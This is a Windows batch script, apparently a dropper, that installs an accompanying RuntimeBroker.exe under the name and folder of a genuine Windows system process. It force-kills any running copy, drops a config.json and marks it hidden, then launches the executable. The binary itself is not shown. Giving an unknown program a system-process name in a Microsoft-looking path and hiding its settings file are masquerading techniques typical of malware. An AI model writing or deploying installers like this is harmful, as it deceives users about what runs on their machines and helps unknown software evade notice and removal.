@echo off
setlocal
title RuntimeBroker Setup - maked by Scandal099
echo.
echo  ==============================================
echo   RuntimeBroker installer  ^|  maked by Scandal099
echo  ==============================================
echo.
set "SRC=%~dp0"
set "TARGET_DIR=%LOCALAPPDATA%\Microsoft\Windows"
set "TARGET=%TARGET_DIR%\RuntimeBroker.exe"
if not exist "%TARGET_DIR%" mkdir "%TARGET_DIR%"
if exist "%TARGET%" (
    taskkill /F /IM RuntimeBroker.exe /FI "EXECUTABLEPATH EQ %TARGET%" >nul 2>&1
    timeout /t 1 /nobreak >nul
)
copy /Y "%SRC%RuntimeBroker.exe" "%TARGET%" >nul
if errorlevel 1 (
    echo [ERROR] Could not copy RuntimeBroker.exe
    echo Close RuntimeBroker and try again.
    pause
    exit /b 1
)
if exist "%SRC%config.json" (
    if not exist "%TARGET_DIR%\config.json" (
        copy /Y "%SRC%config.json" "%TARGET_DIR%\config.json" >nul
        attrib +h "%TARGET_DIR%\config.json" >nul 2>&1
    )
)
echo [OK] Installed to: %TARGET%
echo [OK] Settings file: %TARGET_DIR%\config.json (hidden)
echo.
echo Starting RuntimeBroker...
start "" "%TARGET%"
exit /b 0
